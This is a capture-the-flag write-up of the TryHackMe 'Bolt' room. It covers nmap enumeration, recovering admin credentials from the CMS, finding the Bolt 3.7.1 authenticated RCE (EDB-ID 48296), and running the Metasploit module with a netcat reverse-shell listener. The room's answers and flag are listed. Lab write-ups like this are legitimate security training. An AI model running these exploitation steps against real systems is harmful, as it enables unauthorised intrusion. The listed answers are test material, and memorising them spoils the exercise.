# Bolt

A hero is unleashed

## Task 1. Deploy the machine

<img src="images/Bolt_1.png" title="" alt="" width="888"/>

This room is designed for users to get familiar with the Bolt CMS and how it can be exploited using Authenticated Remote Code Execution. You should wait for at least 3-4 minutes for the machine to start properly.

If you have any queries or feedback you can reach me through the TryHackMe [Discord server](https://discord.gg/F7ERYzz) or through [Twitter](https://twitter.com/0x9747/).

### Questions

Start the machine

> No answer needed

## Task 2. Hack your way into the machine!

**A hero is unleashed**

Once you have successfully deployed the VM , enumerate it before finding the flag in the machine.

### Practicing

Add to `/etc/host`:

```bash
su
echo "10.10.218.91 bolt.thm" >> /etc/hosts

# At the end of the room
# To clean up the last line from the /etc/hosts file
sed -i '$ d' /etc/hosts
```

#### Q1 What port number has a web server with a CMS running?

Firstly, scan with Nmap `sudo nmap -sS -sV -p- 10.49.172.211` : 

```bash
root@ip-10-49-88-125:~# sudo nmap -sS -sV -p- 10.49.172.211
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-11-30 15:26 UTC
Nmap scan report for ip-10-49-172-211.ap-south-1.compute.internal (10.49.172.211)
Host is up (0.00027s latency).
Not shown: 65532 closed tcp ports (reset)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http    Apache httpd 2.4.29 ((Ubuntu))
8000/tcp open  http    (PHP 7.2.32-1)
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port8000-TCP:V=7.94SVN%I=7%D=11/30%Time=6B0D95B0%P=x86_64-pc-linux-gnu%
SF:r(GetRequest,2402,"HTTP/1\.0\x20200\x20OK\r\nDate:\x20Mon,\x2030\x20Nov
SF:\x202026\x2015:26:39\x20GMT\r\nConnection:\x20close\r\nX-Powered-By:\x2
SF:0PHP/7\.2\.32-1\+ubuntu18\.04\.1\+deb\.sury\.org\+1\r\nCache-Control:\x
SF:20public,\x20s-maxage=600\r\nDate:\x20Mon,\x2030\x20Nov\x202026\x2015:2
SF:6:39\x20GMT\r\nContent-Type:\x20text/html;\x20charset=UTF-8\r\nX-Debug-
SF:Token:\x20af7815\r\n\r\n<!doctype\x20html>\n<html\x20lang=\"en-GB\">\n\
SF:x20\x20\x20\x20<head>\n\x20\x20\x20\x20\x20\x20\x20\x20<meta\x20charset
SF:=\"utf-8\">\n\x20\x20\x20\x20\x20\x20\x20\x20<meta\x20name=\"viewport\"
SF:\x20content=\"width=device-width,\x20initial-scale=1\.0\">\n\x20\x20\x2
SF:0\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20<title>Bolt\x20\|\
SF:x20A\x20hero\x20is\x20unleashed</title>\n\x20\x20\x20\x20\x20\x20\x20\x
SF:20<link\x20href=\"https://fonts\.googleapis\.com/css\?family=Bitter\|Ro
SF:boto:400,400i,700\"\x20rel=\"stylesheet\">\n\x20\x20\x20\x20\x20\x20\x2
SF:0\x20<link\x20rel=\"stylesheet\"\x20href=\"/theme/base-2018/css/bulma\.
SF:css\?8ca0842ebb\">\n\x20\x20\x20\x20\x20\x20\x20\x20<link\x20rel=\"styl
SF:esheet\"\x20href=\"/theme/base-2018/css/theme\.css\?6cb66bfe9f\">\n\x20
SF:\x20\x20\x20\t<meta\x20name=\"generator\"\x20content=\"Bolt\">\n\x20\x2
SF:0\x20\x20\t<link\x20rel=\"canonical\"\x20href=\"http://0\.0\.0\.0:8000/
SF:\">\n\x20\x20\x20\x20</head>\n\x20\x20\x20\x20<body\x20class=\"front\">
SF:\n\x20\x20\x20\x20\x20\x20\x20\x20<a\x20")%r(FourOhFourRequest,16C3,"HT
SF:TP/1\.0\x20404\x20Not\x20Found\r\nDate:\x20Mon,\x2030\x20Nov\x202026\x2
SF:015:26:39\x20GMT\r\nConnection:\x20close\r\nX-Powered-By:\x20PHP/7\.2\.
SF:32-1\+ubuntu18\.04\.1\+deb\.sury\.org\+1\r\nCache-Control:\x20private,\
SF:x20must-revalidate\r\nDate:\x20Mon,\x2030\x20Nov\x202026\x2015:26:39\x2
SF:0GMT\r\nContent-Type:\x20text/html;\x20charset=UTF-8\r\npragma:\x20no-c
SF:ache\r\nexpires:\x20-1\r\nX-Debug-Token:\x20b28c0e\r\n\r\n<!doctype\x20
SF:html>\n<html\x20lang=\"en\">\n\x20\x20\x20\x20<head>\n\x20\x20\x20\x20\
SF:x20\x20\x20\x20<meta\x20charset=\"utf-8\">\n\x20\x20\x20\x20\x20\x20\x2
SF:0\x20<meta\x20name=\"viewport\"\x20content=\"width=device-width,\x20ini
SF:tial-scale=1\.0\">\n\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x2
SF:0\x20\x20\x20<title>Bolt\x20\|\x20A\x20hero\x20is\x20unleashed</title>\
SF:n\x20\x20\x20\x20\x20\x20\x20\x20<link\x20href=\"https://fonts\.googlea
SF:pis\.com/css\?family=Bitter\|Roboto:400,400i,700\"\x20rel=\"stylesheet\
SF:">\n\x20\x20\x20\x20\x20\x20\x20\x20<link\x20rel=\"stylesheet\"\x20href
SF:=\"/theme/base-2018/css/bulma\.css\?8ca0842ebb\">\n\x20\x20\x20\x20\x20
SF:\x20\x20\x20<link\x20rel=\"stylesheet\"\x20href=\"/theme/base-2018/css/
SF:theme\.css\?6cb66bfe9f\">\n\x20\x20\x20\x20\t<meta\x20name=\"generator\
SF:"\x20content=\"Bolt\">\n\x20\x20\x20\x20</head>\n\x20\x20\x20\x20<body>
SF:\n\x20\x20\x20\x20\x20\x20\x20\x20<a\x20href=\"#main-content\"\x20class
SF:=\"vis");
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 20.55 seconds
```

#### Q2 & Q3

Lets access the webpage:

<img src="images/Bolt_2.png" title="" alt="" width="713"/>

> `bolt`:`boltadmin123`

#### Q4


<img src="images/Bolt_3.png" title="" alt="" width="629"/>

So, we access `http://10.49.172.211:8000/bolt`

<img src="images/Bolt_4.png" title="" alt="" width="1564"/>

Once logged in, the Bolt version is at the bottom of the page.

> 3.7.1

#### Q5

Go to `https://www.exploit-db.com/` and search for `Bolt 3.7`. Then, we have 1 entry.

<img src="images/Bolt_5.png" title="" alt="" width="1638"/>

> EDB-ID: 48296

#### Q6

Run `msfconsole search bolt`, we can find:
**exploit/unix/webapp/bolt_authenticated_rce**

#### Q7

```bash
msfconsole -q

setg RHOSTS 10.49.172.211
setg RHOST 10.49.172.211
search bolt
use exploit/unix/webapp/bolt_authenticated_rce
set LHOST tun0
set USERNAME bolt
set PASSWORD boltadmin123
run
```

#### Q8

We need to set up a listener on our machine first: `nc -lnvp 9001`

THM{wh0_d035nt_l0ve5_b0l7_r1gh7?}

### Questions

What port number has a web server with a CMS running?

< 8000

What is the username we can find in the CMS?

> bolt

What is the password we can find for the username?

> boltadmin123

What version of the CMS is installed on the server? (Ex: Name 1.1.1)

> Bolt 3.7.1

There's an exploit for a previous version of this CMS, which allows authenticated RCE. Find it on Exploit DB. What's its EDB-ID?

> 48296

Metasploit recently added an exploit module for this vulnerability. What's the full path for this exploit? (Ex: exploit/....)

Note: If you can't find the exploit module its most likely because your metasploit isn't updated. Run `**apt update**` then `**apt install metasploit-framework**`

> exploit/unix/webapp/bolt_authenticated_rce

Set the **LHOST, LPORT, RHOST, USERNAME, PASSWORD** in msfconsole before running the exploit

> No answer needed

Look for flag.txt inside the machine.

> THM{wh0_d035nt_l0ve5_b0l7_r1gh7?}

---

11:11 PM, 30/11/2026 * Thv0n9K1nG